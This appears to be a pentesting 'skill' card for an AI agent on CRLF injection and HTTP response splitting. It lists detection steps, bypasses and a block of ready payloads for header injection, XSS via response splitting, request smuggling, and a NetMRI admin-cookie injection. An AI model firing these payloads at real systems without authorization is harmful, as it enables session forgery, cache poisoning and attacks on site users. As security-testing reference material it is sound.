---
name: crlf
description: CRLF injection and HTTP response splitting. Unescaped %0d%0a in headers or redirect Locations lets an attacker inject new headers or a whole second response, enabling header injection, response splitting, reflected XSS, Set-Cookie fixation, cache poisoning, and smuggling. Triggers: user input echoed into Location, Set-Cookie, or other response headers; CR/LF bytes surviving validation. Use when newline sequences reach the response header block.
---

# crlf — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `crlf-0d-0a.md`

## Cross-references (full text lives in the sibling skill)

- `email-injections.md` — primary home: `email-injection` skill
- `php-ssrf.md` — primary home: `ssrf` skill
- `pocs-and-polygloths-cheatsheet.md` — primary home: `misc` skill
- `request-smuggling-in-http-2-downgrades.md` — primary home: `http-smuggling` skill

## Cards

<!-- card:crlf-0d-0a.md -->
### ▸ CRLF (%0D%0A) Injection / HTTP Response Splitting
*source: `methodology/cards/vuln/crlf-0d-0a.md`*

# CRLF (%0D%0A) Injection / HTTP Response Splitting

`pentesting-web/crlf-0d-0a.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/crlf-0d-0a.md)

> Injecting carriage-return/line-feed bytes into values that reach response headers, logs, session files, or outbound requests, letting an attacker split responses, inject headers, poison caches, achieve XSS, forge sessions (auth bypass), and smuggle requests.

## Fire when you see (fingerprints)
- User input reflected into a response header (Location:, Set-Cookie:, X-Custom-Header:) — often redirect/url/redirect_uri params
- URL path or query values echoed into Location on 301/302
- Apps using HTTP client libs that build headers from user input (RestSharp AddHeader, Refit [Headers], PHP SoapClient user_agent)
- Line-oriented key=value session/cookie files written pre-auth (cPanel session_id,<secret>; NetMRI SetRawCookie.tdf / SetCookie.tdf; Skipjack- cookie)
- Platforms forwarding unsanitized HTTP input into a clear-text memcache protocol
- WAF that strips literal CR/LF but may normalize UTF-8 first


## Detection
- Inject %0d%0a into reflected-header params and observe whether a new header (e.g. Set-Cookie) appears in the response
- Path-based test: /%0d%0aLocation:%20http://myweb.com and check for injected Location header
- Try duplicate security-sensitive keys and determine first-value-wins vs last-value-wins in the target parser
- For session-file poisoning: create a pre-auth session via failed/incomplete login, trace attacker-controlled header/cookie/login values to the session writer, mutate optional cookie components and compare storage path and encoding branch
- Use scanners CRLFsuite, crlfuzz (Unicode payloads), crlfix; brute-force with Auto_Wordlists crlf.txt


## Exploitation
- HTTP response splitting -> reflected XSS by terminating headers and injecting a body: ?user_input=Value%0d%0a%0d%0a<script>alert('XSS')</script>
- CRLF -> open redirect: /%0d%0aLocation:%20http://example.com
- Log forging: inject %0d%0a to fabricate trusted (127.0.0.1) log entries and cloak actions
- HTTP header injection to enable CORS / plant cookies / bypass XSS filters & SOP
- SSRF / request injection via PHP SoapClient user_agent containing \r\n + full crafted request
- Memcache injection: inject new memcache commands to poison cache and redirect victim credentials to attacker server
- Pre-auth session-file poisoning: value with \r\n creates extra session key=value records (pass=x / hasroot=1 / tfa_verified=1 / successful_internal_auth_with_timestamp=1) promoted into the session map
- Privileged cookie-writer poisoning (NetMRI): SetRawCookie.tdf value=xyz%0d%0aUserName=admin injects identity record read as session identity


## Escalation
- Header injection -> HTTP request smuggling / response queue poisoning: inject Connection: keep-alive then a malicious prefix second request to poison next user's response or cache
- Session-file poisoning -> authentication bypass / privilege escalation when a forged truthy successful-auth timestamp is checked before the real password hash (cPanel returned success without consulting /etc/shadow)
- Representation desync: raw text parser treats CRLF as record boundaries while JSON/binary cache preserves it in one string — sanitization at repair stage removes CRLF only from short pass value, not the already-promoted forged keys
- Cache poisoning / XSS persisted to other users


## Bypasses
- Unicode/control-char line terminators when literal CR/LF filtered: %E2%80%A8 (U+2028), %E2%80%A9 (U+2029), %C2%85 (U+0085); overlong %E5%98%8A=%0A, %E5%98%8D=%0D, %E5%98%BE=> , %E5%98%BC=< 
- Filter that normalizes UTF-8 before validating only literal CR/LF turns the control char into a real newline (Apache HttpClient HTTPCLIENT-1974)
- Optional-secret downgrade: using session_id without the optional <secret> suffix selects the same raw file but disables password encoding so embedded CRLF survives
- WAF evasion via injected Content-Encoding: identity + Content-Length to force attacker bytes to be parsed as response body


## Payloads
```
/%0d%0aSet-Cookie:mycookie=myvalue
/%0d%0aLocation:%20http://example.com
?page=%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E
GET /%20HTTP/1.1%0d%0aHost:%20redacted.net%0d%0aConnection:%20keep-alive%0d%0a%0d%0aGET%20/redirplz... (smuggling prefix)
/netmri/common/SetRawCookie.tdf?name=letmein&value=%78%79%7a%0d%0a%55%73%65%72%4e%61%6d%65%3d%61%64%6d%69%6e
/%0A%E2%80%A8Set-Cookie:%20admin=true
%0d%0aContent-Encoding:%20identity%0d%0aContent-Length:%2030%0d%0a
```


## Tools
- CRLFsuite
- crlfuzz
- crlfix
- Auto_Wordlists/crlf.txt
- ysoserial.net / ysodom (not core)


## Notes
- CR=%0d (\r), LF=%0a (\n); CRLFCRLF (%0d%0a%0d%0a) ends the header block and starts the body
- Sanitizer must run in the FINAL writer, not only in selected callers
- Modern high-impact cases live in application-level HTTP-client code, not just the web-server edge: CVE-2024-45302 RestSharp, CVE-2024-51501 Refit, APISIX Dashboard GHSA-4h3j-f5x9-r6x3, cPanel/WHM CVE-2026-41940 auth bypass, Infoblox NetMRI CVEs


## Diagrams to review (not in text)
- `../images/image (659).png` — Zimbra memcache-injection screenshot: shows the crafted HTTP request body carrying injected memcache commands that poison the cache key so victim credentials (usernames/passwords) are sent to the attacker server — open to see exact injected command bytes and field layout
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (659).png
- `../images/image (637).png` — Zimbra memcache response-desync screenshot: shows how responses are desynced to send attacker IP/port to users whose email the attacker did not know — open to see the desync request/response pairing
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (637).png


## Related
- http-request-smuggling/
- cache-deception/
- login-bypass/
- 11211-memcache/
- open redirect

---

